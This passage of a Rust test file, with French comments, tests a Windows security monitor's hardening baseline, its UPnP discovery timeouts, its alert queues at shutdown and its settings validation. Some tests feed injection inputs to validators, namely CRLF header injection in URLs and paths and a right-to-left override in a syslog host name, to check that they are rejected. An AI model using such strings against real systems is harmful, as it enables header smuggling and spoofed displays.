    assert!(e.contains("illisible") && e.contains("rien n'a été modifié"), "{e}");
    // câblage : appliquer et annuler passent par lire_sauvegarde, plus jamais par unwrap_or_default
    let src = include_str!("baseline.rs");
    for f in ["pub fn appliquer(", "pub fn annuler("] {
        let d = src.find(f).unwrap();
        let corps = &src[d..d + 400];
        assert!(corps.contains("lire_sauvegarde()?"), "{f} lit la sauvegarde par lire_sauvegarde");
    }
    assert!(!src.contains("let mut sauvegarde: Sauvegarde = commun::lire(\"baseline-sauvegarde.json\").unwrap_or_default();"));
    // annuler sans règle appliquée : rien n'est réécrit
    let d = src.find("pub fn annuler(").unwrap();
    assert!(src[d..d + 400].contains("rien à annuler"));
}

#[test]
fn baseline_s215_02_a_04_cablage() {
    let src = include_str!("baseline.rs");
    // S215-03 : une valeur d'origine illisible fait refuser l'application, jamais « désactivé » par défaut
    assert!(!src.contains("audit_effectif(guid).unwrap_or(0)"));
    assert!(!src.contains("journal_actif(canal).unwrap_or(false)"));
    // S215-04 : PowerShell borné à 60 s, tué au-delà
    let d = src.find("fn lire_gestion()").unwrap();
    let corps = &src[d..d + 2500];
    assert!(corps.contains("try_wait()") && corps.contains("enfant.kill()") && corps.contains("from_secs(60)"));
    // S215-02 : le moniteur prend le drapeau de la baseline (et le rend sur chaque chemin)
    let m = include_str!("moniteur.rs");
    assert!(m.contains("p.baseline_occupee.compare_exchange(false, true"), "drapeau pris, pas seulement lu");
    assert!(!m.contains("if !p.baseline_occupee.load(Ordering::Relaxed)"));
    let d = m.find("p.baseline_occupee.compare_exchange(false, true").unwrap();
    let bloc = &m[d..d + 2500];
    assert_eq!(bloc.matches("p.baseline_occupee.store(false, Ordering::Release);").count(), 2, "rendu avant continue et en fin de bloc");
}

#[test]
fn baseline_annuler_ne_masque_aucun_echec_de_restauration() {
    // Prérelecture de #215, D2 : une valeur d'origine non remise (registre, auditpol, journal) garde la règle dans la
    // sauvegarde et le message le dit ; plus d'affirmation « valeurs d'origine remises » sans contrôle
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn annuler(").unwrap();
    let f = src[d..].find("\npub fn ").map(|i| d + i).unwrap();
    let corps = &src[d..f];
    assert!(!corps.contains("let _ = k.set_value"), "écriture de la valeur d'origine contrôlée");
    assert!(!corps.contains("let _ = k.delete_value"), "suppression contrôlée");
    assert!(corps.contains(".map(|o| o.status.success())"), "code de sortie d'auditpol contrôlé");
    assert!(corps.contains("remise &= evenements::activer_journal(canal, false)"), "retour de la coupure du journal contrôlé");
    assert!(corps.contains("sauvegarde.regles.insert(r.id.to_string(), origine)"), "règle non remise gardée dans la sauvegarde");
    assert!(!corps.contains("valeurs d'origine remises dans le registre"), "plus d'affirmation sans contrôle");
    // D1 : protection du dossier en échec, ni application ni annulation
    let d = src.find("fn lire_sauvegarde()").unwrap();
    assert!(src[d..d + 600].contains("commun::echec_protection().is_some()"));
}

#[test]
fn baseline_b3_aucune_cle_en_conflit_sauf_plus_stricte_declaree() {
    // Relecture de la baseline du 2026-11-20, B3 (a) : deux règles qui posent la même clé et le même nom avec des
    // valeurs différentes ne sont admises que si l'une est déclarée plus stricte que l'autre (PLUS_STRICTES)
    use crate::baseline::{Mecanisme::Registre, Valeur::Dword, PLUS_STRICTES, REGLES};
    let mut poses: Vec<(&str, &str, &str, String)> = Vec::new();
    for r in REGLES {
        for m in r.mecanismes {
            if let Registre { cle, nom, valeur } = m {
                poses.push((r.id, cle, nom, match valeur { Dword(n) => n.to_string(), crate::baseline::Valeur::Texte(t) => t.to_string() }));
            }
        }
    }
    let mut conflits = Vec::new();
    for (i, a) in poses.iter().enumerate() {
        for b in &poses[i + 1..] {
            if a.1.eq_ignore_ascii_case(b.1) && a.2.eq_ignore_ascii_case(b.2) && a.3 != b.3 {
                let declare = |x: &str, y: &str| PLUS_STRICTES.iter().any(|(n, v, acc)| n.eq_ignore_ascii_case(a.2) && v.to_string() == x && acc.iter().any(|w| w.to_string() == y));
                if !declare(&a.3, &b.3) && !declare(&b.3, &a.3) {
                    conflits.push(format!("{} et {} : {} / {}", a.0, b.0, a.1, a.2));
                }
            }
        }
    }
    assert!(conflits.is_empty(), "clés en conflit non déclarées : {conflits:?}");
    // la seule paire connue est bien déclarée
    assert!(PLUS_STRICTES.iter().any(|(n, v, acc)| *n == "EnableControlledFolderAccess" && *v == 2 && acc.contains(&1)));
}

#[test]
fn baseline_b3_recommande_apres_renforce_ne_retrograde_pas() {
    // B3 (b) et (c) : la valeur d'audit (2) n'est pas écrite quand le blocage (1) est appliqué ou appliqué en même
    // temps ; et le blocage satisfait la règle d'audit, donc pas de « non conforme » ni de BAS-001 à tort
    use crate::baseline::{ecriture_retenue, valeur_satisfaite, Valeur::Dword};
    let cle = r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\Controlled Folder Access";
    let nom = "EnableControlledFolderAccess";
    let blocage = Dword(1);
    let audit = Dword(2);
    assert!(!ecriture_retenue(cle, nom, &audit, &[(cle, nom, &blocage)]), "audit après blocage : pas d'écriture");
    assert!(ecriture_retenue(cle, nom, &blocage, &[(cle, nom, &audit)]), "blocage après audit : écrit");
    assert!(ecriture_retenue(cle, nom, &audit, &[]), "audit seul : écrit");
    assert!(ecriture_retenue(cle, nom, &audit, &[(cle, nom, &audit)]), "même valeur : écrite");
    assert!(valeur_satisfaite(nom, &audit, Some("1")), "blocage satisfait l'audit");
    assert!(valeur_satisfaite(nom, &audit, Some("2")));
    assert!(!valeur_satisfaite(nom, &audit, Some("0")), "désactivé ne satisfait pas l'audit");
    assert!(!valeur_satisfaite(nom, &blocage, Some("2")), "l'audit ne satisfait pas le blocage");
    assert!(!valeur_satisfaite(nom, &audit, None));
    assert!(!valeur_satisfaite("AutreNom", &audit, Some("1")), "relation limitée à la valeur déclarée");
    // câblage : appliquer filtre ses écritures, verifier_mecanisme passe par valeur_satisfaite
    let src = include_str!("baseline.rs");
    assert!(src.contains("if a_poser && ecriture_retenue(cle, nom, valeur, &autres) && !deja_plus_stricte(nom, valeur, lire_registre(cle, nom).as_deref()) {"));
    assert!(src.contains("(Some(valeur_satisfaite(nom, valeur, actuel.as_deref()))"));
}

#[test]
fn baseline_s215_07_a_09_cablage() {
    let src = include_str!("baseline.rs");
    // S215-07 : une erreur d'accès autre que « introuvable » vaut « présente »
    let d = src.find("fn lire_sauvegarde()").unwrap();
    let corps = &src[d..d + 1200];
    assert!(corps.contains("symlink_metadata") && corps.contains("ErrorKind::NotFound"));
    assert!(!corps.contains(".exists()"));
    // S215-08 : PowerShell sans entrée standard héritée
    let d = src.find("fn lire_gestion()").unwrap();
    assert!(src[d..d + 2500].contains(".stdin(std::process::Stdio::null())"));
    // S215-09 : « premier » consommé dans le bloc de la baseline, pas après
    let m = include_str!("moniteur.rs");
    let d = m.find("p.baseline_occupee.compare_exchange(false, true").unwrap();
    let bloc = &m[d..d + 3000];
    let fin = bloc.find("p.baseline_occupee.store(false, Ordering::Release);\r\n                        // Consommé")
        .or_else(|| bloc.find("p.baseline_occupee.store(false, Ordering::Release);\n                        // Consommé"));
    assert!(fin.is_some(), "premier remis à faux dans le bloc, après avoir rendu le drapeau");
}

#[test]
fn baseline_s216_01_a_03_cablage() {
    let src = include_str!("baseline.rs");
    let d = src.find("pub fn appliquer(").unwrap();
    let corps = &src[d..d + 4000];
    // S216-01 : une règle déjà appliquée ne retient une écriture que si sa valeur est vraiment en place
    assert!(corps.contains("(sauvegarde.regles.contains_key(r.id) && valeur_satisfaite(nom, valeur, lire_registre(cle, nom).as_deref()))"),
        "retenue seulement si la valeur plus stricte est en place");
    assert!(!corps.contains(".filter(|r| sauvegarde.regles.contains_key(r.id) || regles.iter().any(|x| x.id == r.id))"),
        "plus de retenue sur le seul marquage « appliquée »");
    // S216-02 : origine reprise de la règle déjà appliquée sur la même clé
    assert!(corps.contains("origines_connues.get(&cle_origine.to_ascii_lowercase())"));
    // S216-03 : l'application automatique ne passe plus par-dessus une opération demandée par l'interface
    let m = include_str!("moniteur.rs");
    assert!(m.contains("!p.baseline_commande_recue.load(Ordering::Acquire)"));
    assert!(m.contains("if matches!(c.valeur.as_deref(), Some(\"appliquer\") | Some(\"annuler\")) {"), "une réévaluation ne compte pas");
}

#[test]
fn baseline_b4_etat_effectif_de_defender() {
    // Relecture de la baseline du 2026-11-20, B4 : une règle Defender posée dans le registre n'est conforme que si
    // Defender l'applique ; Defender passif ou réglage ignoré = « sans effet » ; état illisible = jamais conforme
    use crate::baseline::{effet_defender, etat_regle, Effet, Mecanisme::Registre, Valeur::{Dword, Texte}};
    use crate::defender::{prefs_depuis, PrefsDefender};
    use std::collections::HashMap;
    use wmi::Variant;
    let asr_cle = r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules";
    let guid = "BE9BA2D9-53EA-4CDC-84E5-9B1EEEE46550";
    // lecture de MSFT_MpPreference
    let mut o: HashMap<String, Variant> = HashMap::new();
    o.insert("PUAProtection".into(), Variant::UI1(1));
    o.insert("DisableRemovableDriveScanning".into(), Variant::Bool(false));
    o.insert("EnableControlledFolderAccess".into(), Variant::UI1(1));
    o.insert("AttackSurfaceReductionRules_Ids".into(), Variant::Array(vec![Variant::String(guid.to_lowercase())]));
    o.insert("AttackSurfaceReductionRules_Actions".into(), Variant::Array(vec![Variant::UI1(1)]));
    let p: PrefsDefender = prefs_depuis(&o);
    assert_eq!(p.valeurs.get("PUAProtection").map(String::as_str), Some("1"));
    assert_eq!(p.valeurs.get("DisableRemovableDriveScanning").map(String::as_str), Some("0"));
    assert_eq!(p.asr.get(guid).map(String::as_str), Some("1"), "GUID mis en majuscules");
    let pua = Registre { cle: r"SOFTWARE\Policies\Microsoft\Windows Defender", nom: "PUAProtection", valeur: Dword(1) };
    let usb = Registre { cle: r"SOFTWARE\Policies\Microsoft\Windows Defender\Scan", nom: "DisableRemovableDriveScanning", valeur: Dword(0) };
    let cfa_audit = Registre { cle: r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\Controlled Folder Access", nom: "EnableControlledFolderAccess", valeur: Dword(2) };
    let asr_ok = Registre { cle: asr_cle, nom: guid, valeur: Texte("1") };
    let asr_audit = Registre { cle: asr_cle, nom: guid, valeur: Texte("2") };
    let asr_absente = Registre { cle: asr_cle, nom: "D4F940AB-401B-4EFC-AADC-AD5F3C50688A", valeur: Texte("1") };
    let hors = Registre { cle: r"SOFTWARE\Policies\Microsoft\Windows NT\DNSClient", nom: "EnableMulticast", valeur: Dword(0) };
    let interrupteur = Registre { cle: r"SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR", nom: "ExploitGuard_ASR_Rules", valeur: Dword(1) };
    // Defender actif
    assert_eq!(effet_defender(&pua, Some(&p), "Normal"), Effet::Conforme);
    assert_eq!(effet_defender(&usb, Some(&p), "Normal"), Effet::Conforme, "booléen faux = 0");
    assert_eq!(effet_defender(&cfa_audit, Some(&p), "Normal"), Effet::Conforme, "blocage effectif satisfait l'audit");
    assert_eq!(effet_defender(&asr_ok, Some(&p), "Normal"), Effet::Conforme);
    assert!(matches!(effet_defender(&asr_audit, Some(&p), "Normal"), Effet::SansEffet(r) if r.contains("valeur 1")), "action différente");
    assert!(matches!(effet_defender(&asr_absente, Some(&p), "Normal"), Effet::SansEffet(r) if r.contains("absente")));
    assert_eq!(effet_defender(&hors, Some(&p), "Normal"), Effet::NonConcerne);
    assert_eq!(effet_defender(&interrupteur, Some(&p), "Normal"), Effet::NonConcerne);
    // Defender passif, ou pas l'antivirus actif
    for mode in ["Passive Mode", "SxS Passive Mode", "EDR Block Mode", "Not running"] {
        assert!(matches!(effet_defender(&pua, Some(&p), mode), Effet::SansEffet(r) if r.contains("pas l'antivirus actif")), "{mode}");
    }
    // illisible : jamais conforme
    assert_eq!(effet_defender(&pua, None, "Normal"), Effet::Illisible);
    assert_eq!(effet_defender(&pua, Some(&p), ""), Effet::Illisible);
    assert_eq!(effet_defender(&Registre { cle: r"x", nom: "MpCloudBlockLevel", valeur: Dword(2) }, Some(&p), "Normal"), Effet::Illisible, "propriété absente de la lecture");
    // état de la règle
    assert_eq!(etat_regle("conforme", &[Effet::Conforme, Effet::NonConcerne]).0, "conforme");
    let (e, note) = etat_regle("conforme", &[Effet::SansEffet("Defender passif".into())]);
    assert_eq!(e, "sans effet");
    assert!(note.contains("Defender passif"));
    assert_eq!(etat_regle("conforme", &[Effet::Illisible]).0, "inconnu", "illisible n'est jamais conforme");
    assert_eq!(etat_regle("non conforme", &[Effet::Conforme]).0, "non conforme", "le registre reste la première condition");
    // câblage : evaluer lit l'état effectif et passe par etat_regle ; le score ne compte que « conforme »
    let src = include_str!("baseline.rs");
    assert!(src.contains("let (etat, mut note) = etat_regle(etat_registre, &effets);"));
    assert!(src.contains("let (mode, prefs) = defender_borne();"));
    // S217-02 : lecture de Defender bornée, jamais relancée tant qu'une lecture est bloquée
    assert!(src.contains("rx.recv_timeout(std::time::Duration::from_secs(30)).unwrap_or_default()"));
    assert!(src.contains("if EN_COURS.swap(true, Ordering::AcqRel) {"));
}

#[test]
fn baseline_t2_table_des_regles() {
    // Relecture de la baseline du 2026-11-20, T2 : identifiants uniques ; GUID ASR et d'audit bien formés, sans doublon
    use crate::baseline::{Mecanisme::{Audit, Registre}, REGLES};
    let mut ids = std::collections::HashSet::new();
    for r in REGLES {
        assert!(ids.insert(r.id), "identifiant en double : {}", r.id);
    }
    let guid_ok = |g: &str| {
        let g = g.trim_matches(|c| c == '{' || c == '}');
        let parties: Vec<&str> = g.split('-').collect();
        parties.len() == 5 && [8, 4, 4, 4, 12].iter().zip(&parties).all(|(n, p)| p.len() == *n && p.chars().all(|c| c.is_ascii_hexdigit()))
    };
    let (mut asr, mut audit) = (std::collections::HashSet::new(), std::collections::HashSet::new());
    for r in REGLES {
        for m in r.mecanismes {
            match m {
                Registre { cle, nom, .. } if cle.ends_with(r"\ASR\Rules") => {
                    assert!(guid_ok(nom), "GUID ASR mal formé : {nom} ({})", r.id);
                    assert!(asr.insert(nom.to_uppercase()), "GUID ASR en double : {nom}");
                }
                Audit { guid, .. } => {
                    assert!(guid_ok(guid), "GUID d'audit mal formé : {guid} ({})", r.id);
                    assert!(audit.insert(guid.to_uppercase()), "GUID d'audit en double : {guid}");
                }
                _ => {}
            }
        }
    }
    assert_eq!(asr.len(), 15);
    assert_eq!(audit.len(), 14);
}

#[test]
fn baseline_b5_lsa_sans_verrou_et_taille_de_journal() {
    // Relecture de la baseline du 2026-11-20, B5, d'après l'essai en VM du même jour (génération 2, Secure Boot) :
    // RunAsPPL = 2 (sans verrou UEFI), refusée avant Windows 11 22H2 ; 1 satisfait la règle sans être jamais posée
    use crate::baseline::{lsa_applicable, taille_effective, valeur_satisfaite, Mecanisme::Registre, Valeur::Dword, REGLES};
    let lsa = REGLES.iter().find(|r| r.id == "systeme.lsa").unwrap();
    assert!(lsa.mecanismes.iter().any(|m| matches!(m, Registre { nom: "RunAsPPL", valeur: Dword(2), .. })), "valeur 2 posée");
    assert!(!lsa.mecanismes.iter().any(|m| matches!(m, Registre { nom: "RunAsPPL", valeur: Dword(1), .. })), "jamais le verrou UEFI");
    assert!(lsa.compat.contains("22H2"), "compatibilité dite");
    assert!(valeur_satisfaite("RunAsPPL", &Dword(2), Some("1")), "protection avec verrou : conforme");
    assert!(!valeur_satisfaite("RunAsPPL", &Dword(2), Some("0")));
    assert!(lsa_applicable(Some(22621)) && lsa_applicable(Some(26300)));
    assert!(!lsa_applicable(Some(22000)) && !lsa_applicable(Some(19045)), "Windows 10 et 11 21H2 : refusée");
    assert!(!lsa_applicable(None), "build illisible : refusée");
    // taille effective d'un journal, lue dans « wevtutil gl »
    let sortie = "name: Security\r\nenabled: true\r\nlogging:\r\n  logFileName: Security.evtx\r\n  retention: false\r\n  autoBackup: false\r\n  maxSize: 20971520\r\n";
    assert_eq!(taille_effective(sortie), Some(20_971_520));
    assert_eq!(taille_effective("maxSize: abc"), None);
    assert_eq!(taille_effective(""), None);
    crate::tests::torturer_texte("  maxSize: 20971520\r\n", &mut |t| { let _ = taille_effective(t); });
    // câblage : la taille d'origine est relevée à l'application et remise à l'annulation ; LSA refusée avant 22H2
    let src = include_str!("baseline.rs");
    assert!(src.contains("origine.push((format!(\"taille|{canal}\"), Some(taille.to_string())));"));
    assert!(src.contains("[\"taille\", canal] => {"));
    assert!(src.contains("if regles.iter().any(|r| r.id == \"systeme.lsa\") && retirer_lsa(demandees, lsa_applicable(build_windows()))? {"));
    // Prérelecture de #218, D1 : avant 22H2, la règle est écartée d'un profil (le reste s'applique), refusée seule,
    // et sortie du score
    use crate::baseline::retirer_lsa;
    assert_eq!(retirer_lsa(30, true), Ok(false), "22H2 ou plus : gardée");
    assert_eq!(retirer_lsa(30, false), Ok(true), "profil avant 22H2 : écartée, le reste s'applique");
    assert!(retirer_lsa(1, false).unwrap_err().contains("rien n'a été modifié"), "seule avant 22H2 : refus");
    assert!(src.contains("if r.id == \"systeme.lsa\" && etat != \"conforme\" && !lsa_ok {"));
}

#[test]
fn chemins_de_profil_masques() {
    assert_eq!(crate::commun::masquer_chemin(r"C:\Users\marie\AppData\Local\Zoom\bin\Zoom.exe"), r"%USERPROFILE%\AppData\Local\Zoom\bin\Zoom.exe");
    assert_eq!(crate::commun::masquer_chemin(r"C:\Program Files\App\a.exe"), r"C:\Program Files\App\a.exe");
}

// ------------------------------------------------------------ revue v6 : N1 à N3 et non-bloquants

/// Variante du mini-fuzz pour les fonctions qui prennent du texte : octets aléatoires (dont non ASCII)
/// convertis par from_utf8_lossy, comme le texte reçu du réseau
pub(crate) fn torturer_texte(valide: &str, f: &mut dyn FnMut(&str)) {
    torturer(valide.as_bytes(), &mut |d| f(&String::from_utf8_lossy(d)));
    for t in ["é", "Révolution", "\u{212A}", "\u{FFFD}\u{FFFD}", "日本語", "\u{1F600}"] {
        f(t);
        f(&format!("{t}{valide}{t}"));
    }
}

/// Audit AUD4-04 : un appareil du réseau local qui répond à la découverte UPnP octet par octet bloquait le fil NDR
/// (délai par lecture seulement). Échéance globale de la réponse.
#[test]
fn audit_upnp_reponse_goutte_a_goutte_bornee() {
    use std::io::{Read, Write};
    use std::time::{Duration, Instant};
    let ecoute = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let adresse = ecoute.local_addr().unwrap();
    let serveur = std::thread::spawn(move || {
        if let Ok((mut c, _)) = ecoute.accept() {
            let mut t = [0u8; 512];
            let _ = c.read(&mut t);
            let _ = c.write_all(b"HTTP/1.1 200 OK\r\n");
            for _ in 0..40 {
                if c.write_all(b"x").is_err() {
                    break;
                }
                std::thread::sleep(Duration::from_millis(200));
            }
        }
    });
    let debut = Instant::now();
    let r = crate::upnp::http_avec_echeance(adresse, "GET / HTTP/1.1\r\nHost: x\r\n\r\n", Duration::from_secs(2));
    assert!(debut.elapsed() < Duration::from_secs(4), "réponse goutte à goutte : {:?}", debut.elapsed());
    assert!(r.is_none(), "réponse incomplète à l'échéance : abandonnée");
    let _ = serveur.join();
    // Réponse qui finit juste avant l'échéance puis se tait : la dernière lecture ne dépasse pas l'échéance
    let ecoute = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let adresse = ecoute.local_addr().unwrap();
    let serveur = std::thread::spawn(move || {
        if let Ok((mut c, _)) = ecoute.accept() {
            let mut t = [0u8; 512];
            let _ = c.read(&mut t);
            std::thread::sleep(Duration::from_millis(1500));
            let _ = c.write_all(b"HTTP/1.1 200 OK\r\n");
            std::thread::sleep(Duration::from_secs(6));
        }
    });
    let debut = Instant::now();
    let _ = crate::upnp::http_avec_echeance(adresse, "GET / HTTP/1.1\r\nHost: x\r\n\r\n", Duration::from_secs(2));
    assert!(debut.elapsed() < Duration::from_millis(2800), "échéance dépassée par la dernière lecture : {:?}", debut.elapsed());
    let _ = serveur.join();
    // Échéance nulle (passage UPnP épuisé) : rien n'est tenté
    let debut = Instant::now();
    assert!(crate::upnp::http_avec_echeance(adresse, "GET / HTTP/1.1\r\n\r\n", Duration::ZERO).is_none());
    assert!(debut.elapsed() < Duration::from_millis(100));
    assert!(crate::upnp::ECHEANCE_PASSAGE <= Duration::from_secs(30));
    // Échéance du passage UPnP entier (relecture de #55, D2) : une requête du passage n'attend jamais au-delà de la fin
    // du passage, même si l'échéance d'une réponse (10 s) est plus loin ; fin dépassée : rien n'est tenté
    let ecoute = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let adresse = ecoute.local_addr().unwrap();
    let serveur = std::thread::spawn(move || {
        if let Ok((c, _)) = ecoute.accept() {
            std::thread::sleep(Duration::from_secs(4));
            drop(c);
        }
    });
    let debut = Instant::now();
    assert!(crate::upnp::http_test(adresse, "GET / HTTP/1.1\r\n\r\n", Instant::now() + Duration::from_millis(500)).is_none());
    assert!(debut.elapsed() < Duration::from_millis(1500), "fin du passage ignorée : {:?}", debut.elapsed());
    let _ = serveur.join();
    let debut = Instant::now();
    assert!(crate::upnp::http_test(adresse, "GET / HTTP/1.1\r\n\r\n", Instant::now()).is_none());
    assert!(debut.elapsed() < Duration::from_millis(100));
}

/// Audit AUD4-02, AUD4-03 : tables de déduplication alimentées par des adresses du réseau, jamais purgées
#[test]
fn audit_tables_de_deduplication_bornees() {
    use std::collections::HashMap;
    use std::time::{Duration, Instant};
    let mut m: HashMap<u32, Instant> = HashMap::new();
    let maintenant = Instant::now();
    for i in 0..100u32 {
        m.insert(i, maintenant.checked_sub(Duration::from_secs(u64::from(i) * 60)).unwrap_or(maintenant));
    }
    crate::commun::purger_anciens(&mut m, Duration::from_secs(30 * 60 + 30), 1000);
    assert_eq!(m.len(), 31, "entrées de plus de 30 min retirées");
    crate::commun::purger_anciens(&mut m, Duration::from_secs(86400), 10);
    assert_eq!(m.len(), 10, "au-delà du maximum, les plus anciennes retirées");
    assert!(m.contains_key(&0) && !m.contains_key(&30), "les plus récentes gardées");
}

#[test]
fn n1_upnp_sans_panique_sur_utf8_coupe() {
    // Cas reproduit par la revue : bloc de 2 octets invalides en UTF-8
    let r = crate::upnp::reponse_test(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n2\r\n\xff\xff\r\n0\r\n\r\n");
    assert_eq!(r.map(|(s, _)| s), Some(200));
    // « é » (2 octets) coupé entre deux blocs : le texte final est reconstitué
    let corps = b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n2\r\nR\xc3\r\n9\r\n\xa9volution\r\n0\r\n\r\n";
    assert_eq!(crate::upnp::reponse_test(corps).unwrap().1, "Révolution");
    assert_eq!(crate::upnp::dechunker_test(b"4\r\nWiki\r\n5\r\npedia\r\n0\r\n\r\n"), b"Wikipedia");
    torturer(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n4\r\nWiki\r\n5\r\npedia\r\n0\r\n\r\n", &mut |d| {
        let _ = crate::upnp::reponse_test(d);
        let _ = crate::upnp::dechunker_test(d);
    });
    assert!(crate::upnp::decouper_url_test("http://192.168.1.254:5000/desc.xml").is_some());
    assert!(crate::upnp::decouper_url_test("http://203.0.113.9/desc.xml").is_none(), "jamais de requête vers Internet");
    // Chemin avec retour à la ligne ou espace (en-têtes ajoutés à la requête) : refusé
    assert!(crate::upnp::decouper_url_test("http://192.168.1.1/d.xml\r\nX-Injecte: 1").is_none());
    assert!(crate::upnp::decouper_url_test("http://192.168.1.1/a b").is_none());
    assert!(!crate::upnp::chemin_sur_test("/ctl\r\nHost: x") && crate::upnp::chemin_sur_test("/upnp/control/WANIPConn1"));
}

/// Relecture de #61 : à l'arrêt, une alerte de persistance d'un relevé encore en cours (déjà retirée de la référence
/// demarrage.json) est attendue et récupérée, jamais perdue
#[test]
fn phase1_persistance_videe_a_l_arret() {
    use crate::moniteur::vider_persistance;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Mutex};
    use std::time::Duration;
    let en_cours = Arc::new(AtomicBool::new(true));
    let file: Arc<Mutex<Vec<crate::commun::Alerte>>> = Arc::new(Mutex::new(Vec::new()));
    let (e, f) = (en_cours.clone(), file.clone());
    // Relevé qui finit 200 ms après la demande d'arrêt
    let fil = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(200));
        f.lock().unwrap().push(crate::commun::Alerte { raisons: "démarrage automatique AJOUTÉ".into(), ..Default::default() });
        e.store(false, Ordering::SeqCst);
    });
    let reste = vider_persistance(&en_cours, &file, Duration::from_secs(5));
    let _ = fil.join();
    assert_eq!(reste.len(), 1, "alerte du relevé en cours perdue à l'arrêt");
    // Rien en cours : retour immédiat, file vidée
    file.lock().unwrap().push(crate::commun::Alerte::default());
    assert_eq!(vider_persistance(&AtomicBool::new(false), &file, Duration::from_secs(5)).len(), 1);
    assert!(file.lock().unwrap().is_empty());
}

/// Phase 1 : à l'arrêt, les alertes encore en file des autres fils (Defender, baseline, extensions, pilotes, DNS,
/// pare-feu, SIEM, détections de processus) sont reprises comme celles de la persistance ; elles étaient perdues
/// si le service s'arrêtait avant le cycle suivant (même défaut que #61 pour la persistance)
#[test]
fn phase1_files_d_alertes_videes_a_l_arret() {
    use crate::commun::Alerte;
    use crate::moniteur::vider_a_l_arret;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::{Arc, Mutex};
    use std::time::Duration;
    let a = |r: &str| Alerte { raisons: r.into(), ..Default::default() };
    let persistance = Mutex::new(vec![a("démarrage automatique AJOUTÉ")]);
    let externes = Mutex::new(vec![a("Defender : protection en temps réel désactivée"), a("baseline : dérive")]);
    let detections = Mutex::new(vec![a("processus : leurre touché")]);
    let (sans_cle, avec_cle) = vider_a_l_arret(&AtomicBool::new(false), &persistance, &[&externes, &detections], Duration::from_secs(5));
    assert_eq!(sans_cle.len(), 1, "persistance");
    let r: Vec<&str> = avec_cle.iter().map(|x| x.raisons.as_str()).collect();
    assert_eq!(r, ["Defender : protection en temps réel désactivée", "baseline : dérive", "processus : leurre touché"]);
    assert!(persistance.lock().unwrap().is_empty() && externes.lock().unwrap().is_empty() && detections.lock().unwrap().is_empty());
    // Ordre : les autres files sont prises APRÈS l'attente du relevé de persistance ; une alerte qu'un fil y pose
    // pendant cette attente est reprise (relecture de #65 : sans ce cas, l'ordre inverse passait)
    let en_cours = Arc::new(AtomicBool::new(true));
    let externes = Arc::new(Mutex::new(Vec::new()));
    let (e, x) = (en_cours.clone(), externes.clone());
    let fil = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(100));
        x.lock().unwrap().push(a("pare-feu : règle ajoutée"));
        std::thread::sleep(Duration::from_millis(100));
        e.store(false, Ordering::SeqCst);
    });
    let (_, avec_cle) = vider_a_l_arret(&en_cours, &Mutex::new(Vec::new()), &[&externes], Duration::from_secs(5));
    let _ = fil.join();
    assert_eq!(avec_cle.len(), 1, "alerte posée pendant l'attente du relevé perdue");
}

/// Audit de sécurité S58-02 : champs texte des réglages en listes fermées (langue, protocole, format, niveau) et hôte
/// syslog sans caractère de contrôle ni de mise en forme (la confirmation pouvait être repoussée hors de l'écran ou
/// inversée) ; les valeurs que l'interface envoie passent
#[test]
fn audit_reglages_champs_texte_fermes() {
    use crate::commun::{reglages_invalides, Config, ConfigSyslog};
    let ok = Config { langue: "en".into(), syslog: ConfigSyslog { actif: true, hote: "siem.exemple.test".into(), ..Default::default() }, ..Default::default() };
    assert_eq!(reglages_invalides(&ok), None);
    for (p, f, n) in [("UDP", "JSON", "Info"), ("TCP", "CEF", "Alerte"), ("UDP", "CEF", "Critique")] {
        let c = Config { syslog: ConfigSyslog { actif: true, hote: "10.0.0.5".into(), protocole: p.into(), format: f.into(), niveau_min: n.into(), ..Default::default() }, ..ok.clone() };
        assert_eq!(reglages_invalides(&c), None, "{p} {f} {n}");
    }
    let mauvais = [
        Config { langue: "fr · syslog : désactivé\n\n".into(), ..ok.clone() },
        Config { langue: "EN".into(), ..ok.clone() },
        Config { syslog: ConfigSyslog { protocole: "udp".into(), ..ok.syslog.clone() }, ..ok.clone() },
        Config { syslog: ConfigSyslog { format: "XML".into(), ..ok.syslog.clone() }, ..ok.clone() },
        Config { syslog: ConfigSyslog { niveau_min: "Tout".into(), ..ok.syslog.clone() }, ..ok.clone() },
        Config { syslog: ConfigSyslog { hote: "siem\u{202E}tset".into(), ..ok.syslog.clone() }, ..ok.clone() },
        Config { syslog: ConfigSyslog { hote: "siem.test\r\n".into(), ..ok.syslog.clone() }, ..ok.clone() },
        Config { syslog: ConfigSyslog { actif: false, hote: "a b".into(), ..ok.syslog.clone() }, ..ok.clone() },
    ];
    for c in mauvais {
        assert!(reglages_invalides(&c).is_some(), "{:?} {:?}", c.langue, c.syslog.hote);
    }
}

/// Audit de sécurité S58-05, S58-06, S58-07 : champs remplis d'espaces (la confirmation en administrateur montrait
/// l'adresse légitime suivie de blanc, et repoussait hors de l'écran une adresse ajoutée) et « : » dans l'hôte syslog
/// Audit de sécurité S60-01 à S60-03 : remplissage sans espace (destinataire légitime répété, caractères blancs qui ne
/// sont pas des espaces, longue liste d'adresses) : champs SMTP en ASCII imprimable, 10 destinataires au plus, sans
/// doublon ni élément qui ne soit une adresse, 16 adresses de l'API au plus
#[test]
fn audit_champs_listes_bornees() {
    use crate::commun::{lire_reglages, ConfigNotifications};
    use crate::notifications::{preparer, Secrets};
    let actuelle = ConfigNotifications { smtp_serveur: "smtp.exemple.test".into(), smtp_utilisateur: "alertes".into(), ..Default::default() };
    let essai = |d: &str| { let mut s = Secrets::default(); preparer(&actuelle, &ConfigNotifications { destinataires: d.into(), ..actuelle.clone() }, &Secrets::default(), &mut s) };
    let dix: Vec<String> = (0..10).map(|i| format!("a{i}@exemple.test")).collect();
